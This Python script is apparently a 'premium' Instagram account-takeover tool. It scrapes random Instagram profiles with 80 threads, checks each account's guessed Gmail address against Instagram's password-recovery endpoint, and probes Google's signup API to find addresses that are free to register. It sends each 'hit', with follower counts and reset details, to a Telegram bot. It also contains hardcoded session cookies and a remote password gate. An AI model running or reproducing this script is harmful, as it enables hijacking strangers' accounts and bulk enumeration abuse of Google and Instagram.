import os, shutil
import sys
import re
import json
import string
import random
import hashlib
import uuid
import time
from threading import Thread, Timer
import requests
from requests import post as pp
from user_agent import generate_user_agent
from random import choice, randrange
from cfonts import render, say
import os
import time
import shutil
import os

#my obito banner
import shutil
import time
import sys

# Function to print ASCII art in center with animation
def print_centered_ascii(ascii_art, color="", delay=0.0005, line_delay=0.003):
    lines = ascii_art.splitlines()
    try:
        columns = shutil.get_terminal_size().columns
    except:
        columns = 80  # fallback agar terminal size na mile
    
    for line in lines:
        centered_line = line.center(columns)
        for char in centered_line:
            sys.stdout.write(color + char + "\033[0m")
            sys.stdout.flush()
            time.sleep(delay)  # fast character delay
        print()
        time.sleep(line_delay)  # fast line delay

# Example RED color
RED = "\033[91m"

# --- CLEAN ASCII ART ---
ascii_art = """

⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡀⣄⣄⡒⠀⣀⣤⣰⡳⠐⢀⣀⡤⠀⢀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⢆⣞⣦⣾⣿⣿⣿⣾⣿⣿⣿⣿⣷⣾⣿⣽⣿⣞⣏⣬⣤⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⢀⣼⡰⣷⣤⣾⣷⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣩⡁⣤⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠰⠀⢴⣿⣽⣵⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠻⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⣷⣿⣿⣿⣿⡿⣿⣿⣿⣿⣿⣿⣿⣿⣯⣿⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣦⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⡤⢿⣿⢿⣻⣿⢿⡿⣿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣏⠟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⣴⣿⣿⣿⣿⡽⣷⢿⣿⣿⣻⣿⣿⣷⣿⣾⣿⣿⣿⣿⣿⠋⡏⠁⠛⢹⣷⠀⠀⢧⠃⠋⠙⢿⡿⣷⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢺⣿⣿⣿⣿⣦⣽⢹⡞⣿⣿⣿⣿⣿⣿⢰⡟⢻⠁⣿⠁⡜⣤⡗⠊⠉⠀⠈⣤⣤⣼⠀⢠⣤⣤⠀⣴⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⣿⣿⣿⣿⣿⡻⣿⣿⣿⣷⣿⣿⣿⣿⣿⡖⡰⢾⣀⡋⠐⠉⢱⡀⠤⠐⠊⠛⢒⣒⣺⣒⣒⣒⣒⠈⢻⣿⢣⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⣿⣟⣿⣿⣿⣷⣻⣿⣿⣿⣿⣿⣿⣿⣿⣷⡁⢎⡉⠧⣦⠀⢻⠀⣀⣤⣶⣿⣩⣅⣣⣐⡼⠂⢲⣿⣿⣿⡷⣣⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⣟⣾⣿⣿⣿⣿⣿⣿⣿⡿⣾⣿⡿⣟⢷⣻⣷⡤⢈⡑⠺⣤⠗⢋⠡⣴⣶⣿⣿⣿⣿⣯⡅⠠⢩⣿⣿⣿⣷⣹⢥⠀⠀⠀⠀⠀⠀⠀⠀⠀
⣾⣿⡿⣯⣿⣿⠿⣧⣙⠷⡽⣾⡟⣬⢳⣭⢻⣷⢧⡈⡕⣊⢧⠈⢚⣻⣄⣘⣿⣏⣻⣿⡿⢀⢃⣿⣿⣿⣿⣻⣬⣧⠀⠀⠀⠀⠀⠀⠀⠀
⣿⣿⣟⣽⣿⡿⢑⠊⡝⢳⡘⢧⡗⣜⠳⣎⢯⣻⡟⢿⣶⣅⡚⣧⡄⢨⠑⣛⣦⡿⢿⣋⣵⣬⠶⣻⡟⢻⡙⣿⡾⣿⡄⠀⠀⠀⠀⠀⠀⠀
⣟⣾⣿⣼⣿⡷⢈⠒⡨⠡⢎⠹⢑⢎⡳⢍⡞⣭⣷⣈⠛⢿⣿⣞⣿⣯⣝⣍⣰⣰⣿⣮⡑⣾⠱⢣⣟⠦⡑⢞⡿⣝⡿⡀⠀⠀⠀⠀⠀⠀
⣺⣿⣿⣿⣿⠇⡀⢂⠡⢑⠊⠴⡘⢪⠔⡫⢜⢦⢻⣧⡚⢄⠲⢨⣆⠳⣌⣶⡿⢏⠹⣿⣼⡯⣍⢳⣯⠒⡍⢆⣿⢹⡾⣓⠀⠀⠀⠀⠀⠀
⣽⣿⣿⣿⣿⠂⠐⢀⠂⠌⡌⠣⢽⠀⢎⡑⢎⡒⢧⢻⣷⣬⣱⣭⣷⣷⠿⢋⡑⢊⠴⣙⣿⡷⢌⢧⡿⢱⡘⢆⣻⠆⢿⡿⠀⠀⠀⠀⠀⠀
⢻⣿⣿⣿⣿⡁⠄⠂⢈⠐⢄⢣⡾⠈⢆⡘⠤⣉⢆⢫⣽⣆⠉⡍⣿⢀⠣⢌⡘⣂⢖⣼⣿⢿⣎⢺⡟⢤⡙⠦⢼⣇⠺⣟⡄⠀⠀⠀⠀⠀
⢈⢹⣿⣿⣿⣷⣀⠈⠠⠈⣤⣺⣿⠐⢢⢀⠣⣰⣬⣿⡿⣿⢧⡘⢿⠠⡘⢄⠓⣬⣾⣏⣹⡚⣷⣼⡏⡒⣌⠓⣾⡏⡕⣯⣅⠀⠀⠀⠀⠀
⠈⠁⢻⣿⣿⣿⣿⣔⡀⢁⣷⡇⣿⠈⡔⣬⣳⣿⡿⢯⣟⡽⣻⢿⣮⣔⣴⣮⣿⠿⠃⡔⣸⡕⣸⣿⡔⡱⢌⠳⣼⡟⣬⢻⡽⠀⠀⠀⠀⠀
⠀⠀⠐⣻⣿⣿⣿⣿⣷⣿⡟⡇⢽⣷⣾⣿⣿⣿⣿⣝⡮⣝⢯⣻⡽⣎⡉⢉⡐⠄⢣⠐⡸⣰⣿⠃⢧⠑⣎⠱⣺⡟⡴⣻⢼⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠻⣿⣿⣿⣿⣿⡿⣧⣿⣿⣿⣿⣿⣿⣿⣿⣷⣹⢎⡷⣹⢟⣿⣄⡰⣈⢆⣱⣼⡿⢁⠎⠤⡉⢆⠱⣹⢯⡑⣿⣿⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣼⢏⡾⣽⣻⣗⠛⣿⡷⢿⡂⠅⡊⠔⡁⠎⣰⣿⠣⠜⣾⡿⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⢹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣯⣿⣿⣿⣆⣿⡡⢘⠠⠡⠌⣠⡿⠣⢉⣼⡟⠁⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⣟⣀⢇⣤⡼⠟⢀⣧⣼⡿⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢘⣿⣿⣿⣿⣿⣿⣿⣿⡿⢏⠻⣿⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⠟⠃⠶⠽⣞⣟⣀⡀⣀⣠⡀⠀⡀⠀⠀
⠀⠀⠀⠀⠀⠀⢀⣀⣌⣿⣿⣿⣿⣿⣿⣿⣏⠓⠀⠀⠌⣣⠿⡿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠋⢂⠀⣠⣄⡠⢷⣬⢳⡝⣧⡻⣽⢻⣗⡿⣶
⠀⠀⠀⣀⣸⣿⢿⣯⣿⣿⡿⣿⣿⣿⣿⠳⢈⠀⠀⠀⠠⣜⠃⠑⠡⠊⢽⡻⢋⠟⢭⠛⠀⠀⠀⠈⠳⣼⣹⣷⣮⣷⣿⣾⣵⣯⡟⣾⣿⣿
⠀⠀⠘⣿⣯⣟⣿⣾⣿⣿⣿⣿⣿⡟⠧⠁⠨⡀⠀⠀⢴⡇⠀⠀⡀⠡⠈⡇⠌⡈⢆⡓⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣯⣝⣾⣿⣿
⠀⠀⢠⣿⡷⣿⣿⣿⣿⣿⣿⣿⡿⢩⠀⠀⠀⢷⠀⠀⣌⠻⡄⢀⠠⢁⠃⠃⢠⠑⡌⣦⣀⣀⣀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⡳⢾⣿⣿⣿
⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⢣⠁⠀⠀⠀⢺⣧⠀⢣⠇⢻⠀⠠⠌⠤⣱⠀⢎⡰⣹⣾⣟⡿⣿⣻⣿⣟⣿⣿⣿⣿⣿⣿⣹⣻⣿⣿⣿
⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣏⣆⣂⣀⣀⣀⣈⣿⣆⣈⣇⣀⣌⣐⣈⣆⣉⣆⣢⣇⣿⣿⣾⣿⣿⣿⣷⣿⣿⣿⣾⣿⣿⣧⣷⣿⣿⠿⠿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
"""

# Show centered ascii
print_centered_ascii(ascii_art, color=RED)
#print(RESET)  # reset color

# Example banner function
def print_banner():
    print("\n=== @Aotpy ===\n")

# Show banner
print_banner()


hit_dustu = kotu_insta = orta_mail = 0
BLUE, RESET, BOLD, YELLOW, RED, GREEN, CYAN, MAGENTA = '\033[94m', '\033[0m', '\033[1m', '\033[93m', '\033[91m', '\033[92m', '\033[96m', '\033[95m'

import time
import sys
import os

# Colors for terminal
RED = "\033[91m"
CYAN = "\033[96m"
RESET = "\033[0m"
BOLD = "\033[1m"

# Big stylish text
text = "🩸  ᗩᴏᴛᴘʏ ✘ ᴢᴇᴜꜱ 🩸"

def animate_text(txt, delay=0.07):
    for char in txt:
        sys.stdout.write(CYAN + BOLD + char + RESET)
        sys.stdout.flush()
        time.sleep(delay)
    print()

# Clear screen before animation
os.system("cls" if os.name == "nt" else "clear")

print(RED + BOLD + "\n🔥 Loading Collab Tool... 🔥\n" + RESET)
animate_text(text, 0.08)
time.sleep(0.7)
print("\n" + RED + BOLD + ">> Tool Activated — Welcome, ᗩᴏᴛᴘʏ ⚡ <<" + RESET)



import requests
import time
import sys

# --------------------------
# CONFIG
# --------------------------
PASSWORD_URL = "https://raw.githubusercontent.com/Uchihaobito2010/Passs.txt/main/Main.txt"  # Replace with your GitHub raw password URL
# --------------------------

def fetch_remote_password():
    try:
        response = requests.get(PASSWORD_URL, timeout=5)
        if response.status_code == 200:
            return response.text.strip()
        else:
            print("❌ Failed to fetch password from server")
            return None
    except Exception as e:
        print(f"⚠️ Error fetching password: {e}")
        return None

def password_loop():
    print("Press Ctrl-C to stop trying.\n")
    while True:
        user_pass = input("🔑 Enter password: ").strip()
        remote_pass = fetch_remote_password()
        if not remote_pass:
            print("⚠️ Could not fetch remote password. Retrying...\n")
            time.sleep(2)
            continue
        if user_pass == remote_pass:
            print("✅ Password correct! Access granted.\n")
            print("🚀 You can now run your premium tool by @Aotpy!\n")
            break
        else:
            print("❌ Incorrect password. Try again.\n")
            time.sleep(1)

def main():
    try:
        password_loop()
    except KeyboardInterrupt:
        print("\n❌ Stopped by user. Exiting...")
        sys.exit()

if __name__ == "__main__":
    main()
    
    import requests, os, time, json
from datetime import datetime

# Tumhara GitHub RAW URL (ye change karo apne repo ka)
URL = "https://raw.githubusercontent.com/Uchihaobito2010/Acess.txt/main/Axess.txt"

def check_config():
    try:
        res = requests.get(URL, timeout=5).text
        cfg = json.loads(res)

        status = cfg.get("status", "expired").lower()
        expire_date = datetime.strptime(cfg.get("expire", "2000-01-01"), "%Y-%m-%d")
        msg = cfg.get("msg", "No message set.")

        today = datetime.now()

        # Status check
        if status != "active":
            print("❌ Tool disabled by admin.")
            os._exit(1)

        # Expiry check
        if today > expire_date:
            print(f"❌ Access expired on {expire_date.date()}")
            os._exit(1)

        print(f"✅ {msg} | Valid till {expire_date.date()}")

    except Exception as e:
        print("⚠️ Error loading config:", e)
        os._exit(1)

# Run config check before main tool
check_config()

print("\n🚀 Main tool chal raha hai...\n")
# --- Yaha tumhara tool ka main code chalega --- watches over it...")

Parasconfig = {
    "instagram_recovery_url": "https://i.instagram.com/api/v1/accounts/send_recovery_flow_email/",
    "ig_sig_key_version": "ig_sig_key_version",
    "signed_body": "signed_body",
    "cookie_value": "mid=ZVfGvgABAAGoQqa7AY3mgoYBV1nP; csrftoken=9y3N5kLqzialQA7z96AMiyAKLMBWpqVj",
    "content_type_header": "Content-Type",
    "cookie_header": "Cookie",
    "user_agent_header": "User-Agent",
    "default_user_agent": (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0"
    ),
    "google_accounts_url": "https://accounts.google.com",
    "google_accounts_domain": "accounts.google.com",
    "referrer_header": "referer",
    "origin_header": "origin",
    "authority_header": "authority",
    "content_type_form": "application/x-www-form-urlencoded; charset=UTF-8",
    "content_type_form_alt": "application/x-www-form-urlencoded;charset=UTF-8",
    "token_file": "tl.txt",
    "Parasdomain": "@gmail.com"
}


ig = '\033[38;5;202m'
ig1 = '\033[38;5;203m'
ig2 = '\033[38;5;204m'
ig3 = '\033[38;5;205m'
ig4 = '\033[38;5;206m'
ig5 = '\033[38;5;207m'
gr = '\x1b[38;5;48m'
W = '\033[38;5;15m'
C = '\033[38;5;39m'
n = '\033[38;5;203m'
GN = '\033[38;5;46m'
gry = '\033[38;5;248m'
yel = '\033[38;5;226m'
yel1 = '\033[38;5;227m'
yel2 = '\033[38;5;228m'
yel3 = '\033[38;5;229m'
yel4 = '\033[38;5;230m'
yel5 = '\033[38;5;231m'
P = '\x1b[1;97m'
B = '\x1b[1;94m'
O = '\x1b[1;96m'
Z = '\x1b[1;30m'
X = '\x1b[1;33m'
F = '\x1b[2;32m'
Z = '\x1b[1;31m'
L = '\x1b[1;95m'
C = '\x1b[2;35m'
A = '\x1b[2;39m'
P = '\x1b[38;5;231m'
J = '\x1b[38;5;208m'
J1 = '\x1b[38;5;202m'
J2 = '\x1b[38;5;203m'
J21 = '\x1b[38;5;204m'
J22 = '\x1b[38;5;209m'
F1 = '\x1b[38;5;76m'
C1 = '\x1b[38;5;120m'
P1 = '\x1b[38;5;150m'
red = "\033[1m\033[31m"
green = "\033[1m\033[32m"
yellow = "\033[1m\033[33m"
blue = "\033[1m\033[34m"
cyan = "\033[1m\033[36m"
magenta = "\033[1m\033[35m"
M = "\033[1m\033[36m"
white = "\033[1m\033[37m"
orange = "\033[1m\033[38;5;208m"
reset = "\033[0m"
O = '\x1b[38;5;208m' ; Y = '\033[1;34m' ; C = '\033[2;35m' ; M = '\x1b[1;37m'
R = "\033[91m"  # 🔴 Red
G = "\033[92m"  # 🟢 Green
Y = "\033[93m"  # 🟡 Yellow
B = "\033[94m"  # 🔵 Blue
M = "\033[95m"  # 🟣 Magenta
C = "\033[96m"  # 🔵 Cyan
W = "\033[97m"  # ⚪ White
reset = "\033[0m"
bold = "\033[1m"

total_hits = 0
hits = 0
bad_insta = 0
bad_email = 0
good_ig = 0
infoinsta = {}


session = requests.Session()

def slow_print(text, delay=0.0015):
   
    for ch in text:
        sys.stdout.write(ch)
        sys.stdout.flush()
        time.sleep(delay)

import os

# Obito theme start
os.system('clear')
print("\033[1;35m" + "═" * 58)
print("\033[1;31m        ☯  𝕆𝔹𝕀𝕋𝕆 𝕃𝕆𝔾𝕀ℕ 𝔾𝔸𝕋𝔼  ☯")
print("\033[1;35m" + "═" * 58 + "\n")

# Obito styled inputs
ID = input('\033[1;34m ▣ 𝕀𝔻 : \033[0m')
print("\033[1;31m" + "—" * 58)
TOKEN = input('\033[1;32m ▣ 𝕋𝕠𝕜𝕖𝕟 : \033[0m')
print("\033[1;35m" + "═" * 58)

# End transition
os.system('clear')



#New banner
import random
import sys
import time
from colorama import Fore
from time import sleep
import os

def combo(s):
    for ASU in s + '\n':
        sys.stdout.write(ASU)
        sys.stdout.flush()
        sleep(1. / 1500)

# New Banner
banner = """
╔════════════════════════════════════════════
     This is a Premium Tool 
     
        Premium TOOL        
                   
   Powered by = z3usx X Aotpy
   
     use and send ss In dm = @Aotpy , z3usx                           
════════════════════════════════════════════╝
"""
combo(banner)


def update_stats():
    stats_line = (
        f"\r{C1}⟪{green}✦ Hits {P1}➤ {J21}{hits}⟫  "
        f"⟪{red}✘ Bad IG {P}➤ {J21}{bad_insta}⟫  "
        f"⟪{cyan}★ Good IG {white}➤ {J21}{good_ig}⟫{reset}"
    )
    sys.stdout.write(stats_line)
    sys.stdout.flush()


def Paras():
    try:
        alphabet = 'azertyuiopmlkjhgfdsqwxcvbn'
        n1 = ''.join(choice(alphabet) for _ in range(randrange(6, 9)))
        n2 = ''.join(choice(alphabet) for _ in range(randrange(3, 9)))
        host = ''.join(choice(alphabet) for _ in range(randrange(15, 30)))
        headers = {
            'accept': '*/*',
            'accept-language': 'ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6',
            Parasconfig["content_type_header"]: Parasconfig["content_type_form_alt"],
            'google-accounts-xsrf': '1',
            Parasconfig["user_agent_header"]: str(generate_user_agent())
        }
        recovery_url = (f"{Parasconfig['google_accounts_url']}/signin/v2/usernamerecovery"
                        "?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB")
        res1 = requests.get(recovery_url, headers=headers)
        match = re.search(
            'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&',
            res1.text
        )
        if match:
            tok = match.group(2)
        else:
            raise Exception("Token bulunamadı")
        cookies = {'__Host-GAPS': host}
        headers2 = {
            Parasconfig["authority_header"]: Parasconfig["google_accounts_domain"],
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            Parasconfig["content_type_header"]: Parasconfig["content_type_form_alt"],
            'google-accounts-xsrf': '1',
            Parasconfig["origin_header"]: Parasconfig["google_accounts_url"],
            Parasconfig["referrer_header"]: ('https://accounts.google.com/signup/v2/createaccount'
                                            '?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&theme=mn'),
            Parasconfig["user_agent_header"]: generate_user_agent()
        }
        data = {
            'f.req': f'["{tok}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
            'deviceinfo': ('[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,'
                           'null,0,1,"",null,null,2,2]')
        }
        response = requests.post(f"{Parasconfig['google_accounts_url']}/_/signup/validatepersonaldetails",
                                 cookies=cookies, headers=headers2, data=data)
        token_line = str(response.text).split('",null,"')[1].split('"')[0]
        host = response.cookies.get_dict().get('__Host-GAPS', host)
        with open(Parasconfig["token_file"], 'w') as f:
            f.write(f"{token_line}//{host}\n")
    except Exception as e:
        print("Paras error in function:", e)
        Paras()


Paras()

def check_gmail(email):
    global bad_email, hits
    try:
        if '@' in email:
            email = email.split('@')[0]
        with open(Parasconfig["token_file"], 'r') as f:
            token_data = f.read().splitlines()[0]
        tl, host = token_data.split('//')
        cookies = {'__Host-GAPS': host}
        headers = {
            Parasconfig["authority_header"]: Parasconfig["google_accounts_domain"],
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            Parasconfig["content_type_header"]: Parasconfig["content_type_form_alt"],
            'google-accounts-xsrf': '1',
            Parasconfig["origin_header"]: Parasconfig["google_accounts_url"],
            Parasconfig["referrer_header"]: f"https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&TL={tl}",
            Parasconfig["user_agent_header"]: generate_user_agent()
        }
        params = {'TL': tl}
        data = (f"continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn"
                f"&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D"
                "&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false"
                "&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22"
                "%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D"
                "&gmscoreversion=undefined&flowName=GlifWebSignIn&")
        response = pp(f"{Parasconfig['google_accounts_url']}/_/signup/usernameavailability",
                      params=params, cookies=cookies, headers=headers, data=data)
        if '"gf.uar",1' in response.text:
            hits += 1
            update_stats()
            full_email = email + Parasconfig["Parasdomain"]
            InfoAcc(email, full_email.split('@')[1])
        else:
            bad_email += 1
            update_stats()
    except Exception as e:
        print("check_gmail error:", e)
        pass

def check(email):
    global good_ig, bad_insta
    ua = generate_user_agent()
    dev = 'android-'
    device_id = dev + hashlib.md5(str(uuid.uuid4()).encode()).hexdigest()[:16]
    uui = str(uuid.uuid4())
    headers = {
        Parasconfig["user_agent_header"]: ua,
        Parasconfig["cookie_header"]: Parasconfig["cookie_value"],
        Parasconfig["content_type_header"]: Parasconfig["content_type_form"]
    }
    data = {
        Parasconfig["signed_body"]: (
            '0d067c2f86cac2c17d655631c9cec2402012fb0a329bcafb3b1f4c0bb56b1f1f.' +
            json.dumps({
                '_csrftoken': '9y3N5kLqzialQA7z96AMiyAKLMBWpqVj',
                'adid': uui,
                'guid': uui,
                'device_id': device_id,
                'query': email
            })
        ),
        Parasconfig["ig_sig_key_version"]: '4'
    }
    response = session.post(Parasconfig["instagram_recovery_url"], headers=headers, data=data).text
    if email in response:
        if Parasconfig["Parasdomain"] in email:
            check_gmail(email)
        good_ig += 1
        update_stats()
    else:
        bad_insta += 1
        update_stats()

def rest(user):
    try:
        headers = {
            'X-Pigeon-Session-Id': '50cc6861-7036-43b4-802e-fb4282799c60',
            'X-Pigeon-Rawclienttime': '1700251574.982',
            'X-IG-Connection-Speed': '-1kbps',
            'X-IG-Bandwidth-Speed-KBPS': '-1.000',
            'X-IG-Bandwidth-TotalBytes-B': '0',
            'X-IG-Bandwidth-TotalTime-MS': '0',
            'X-Bloks-Version-Id': ('c80c5fb30dfae9e273e4009f03b18280'
                                   'bb343b0862d663f31a3c63f13a9f31c0'),
            'X-IG-Connection-Type': 'WIFI',
            'X-IG-Capabilities': '3brTvw==',
            'X-IG-App-ID': '567067343352427',
            Parasconfig["user_agent_header"]: ('Instagram 100.0.0.17.129 Android (29/10; 420dpi; '
                                              '1080x2129; samsung; SM-M205F; m20lte; exynos7904; '
                                              'en_GB; 161478664)'),
            'Accept-Language': 'en-GB, en-US',
            Parasconfig["cookie_header"]: Parasconfig["cookie_value"],
            Parasconfig["content_type_header"]: Parasconfig["content_type_form"],
            'Accept-Encoding': 'gzip, deflate',
            'Host': 'i.instagram.com',
            'X-FB-HTTP-Engine': 'Liger',
            'Connection': 'keep-alive',
            'Content-Length': '356'
        }
        data = {
            Parasconfig["signed_body"]: (
                '0d067c2f86cac2c17d655631c9cec2402012fb0a329bcafb3b1f4c0bb56b1f1f.' +
                '{"_csrftoken":"9y3N5kLqzialQA7z96AMiyAKLMBWpqVj",'
                '"adid":"0dfaf820-2748-4634-9365-c3d8c8011256",'
                '"guid":"1f784431-2663-4db9-b624-86bd9ce1d084",'
                '"device_id":"android-b93ddb37e983481c",'
                '"query":"' + user + '"}'
            ),
            Parasconfig["ig_sig_key_version"]: '4'
        }
        response = session.post(Parasconfig["instagram_recovery_url"], headers=headers, data=data).json()
        return response.get('email', 'no reset')
    except Exception as e:
        print("rest error in function:", e)
        return 'no reset'

def InfoAcc(username, domain):
    global total_hits
    account_info = infoinsta.get(username, {})
    user_id = account_info.get('pk', 0)
    try:
        user_id_int = int(user_id)
    except:
        user_id_int = 0

    # Registration year logic
    if 1 < user_id_int <= 1278889:
        reg_date = 2010
    elif 1279000 <= user_id_int <= 17750000:
        reg_date = 2011
    elif 17750001 <= user_id_int <= 279760000:
        reg_date = 2012
    elif 279760001 <= user_id_int <= 900990000:
        reg_date = 2013
    elif 900990001 <= user_id_int <= 1629010000:
        reg_date = 2014
    elif 1629010001 <= user_id_int <= 2369359761:
        reg_date = 2015
    elif 2369359762 <= user_id_int <= 4239516754:
        reg_date = 2016
    elif 4239516755 <= user_id_int <= 6345108209:
        reg_date = 2017
    elif 6345108210 <= user_id_int <= 10016232395:
        reg_date = 2018
    elif 10016232396 <= user_id_int <= 27238602159:
        reg_date = 2019
    elif 27238602160 <= user_id_int <= 43464475395:
        reg_date = 2020
    elif 43464475396 <= user_id_int <= 50289297647:
        reg_date = 2021
    elif 50289297648 <= user_id_int <= 57464707082:
        reg_date = 2022
    elif 57464707083 <= user_id_int <= 63313426938:
        reg_date = 2023
    else:
        reg_date = "2024 or 2025"

    followers = account_info.get('follower_count', 0)
    try:
        followers = int(followers)
    except:
        followers = 0
    if followers < 50:
        return  

    following = account_info.get('following_count', 0)
    total_hits += 1

    info_text = f"""
⚡ 𝙉𝙀𝙒 𝙃𝙄𝙏 ⚡
────────────────────────────
👤 𝚄𝚂𝙴𝚁     : {username}
📧 𝙴𝙼𝙰𝙸𝙻    : {username}@{domain}
👥 𝙵𝙾𝙻𝙻𝙾𝚆𝙴𝚁𝚂 : {followers}
➡️ 𝙵𝙾𝙻𝙻𝙾𝚆𝙸𝙽𝙶 : {following}
📅 𝚈𝙴𝙰𝚁     : {reg_date}
📝 𝙱𝙸𝙾      : {account_info.get('biography','N/A')}
♻️ 𝚁𝙴𝚂𝙴𝚃    : {rest(username)}
🔗 𝙻𝙸𝙽𝙺     : https://instagram.com/{username}
────────────────────────────
🔥 𝙷𝙸𝚃𝚂     : {total_hits} | @Aotpy X @z3usx
"""
    with open('high_flws.txt', 'a', encoding='utf-8') as f:
        f.write(info_text + "\n")
    try:
        requests.get(f"https://api.telegram.org/bot{TOKEN}/sendMessage?chat_id={ID}&text={info_text}")
    except Exception as e:
        print("Telegram message could not be sent:", e)
        
def Aotpy():
    while True:
        data = {
            'lsd': ''.join(random.choices(string.ascii_letters + string.digits, k=32)),
            'variables': json.dumps({
                'id': int(random.randrange(6345108210, 10016232395)),
                'render_surface': 'PROFILE'
            }),
            'doc_id': '25618261841150840'
        }
        headers = {'X-FB-LSD': data['lsd']}
        try:
            response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
            account = response.json().get('data', {}).get('user', {})
            username = account.get('username')
            if username:
                followers = account.get('follower_count', 0)
                if followers < 50:  
                    continue
                infoinsta[username] = account
                email = username + Parasconfig["Parasdomain"]
                check(email)
        except Exception as e:
            pass

def stats_loop():
    while True:
        update_stats()
        time.sleep(1)

Thread(target=stats_loop, daemon=True).start()


for _ in range(80):
    Thread(target=Aotpy).start()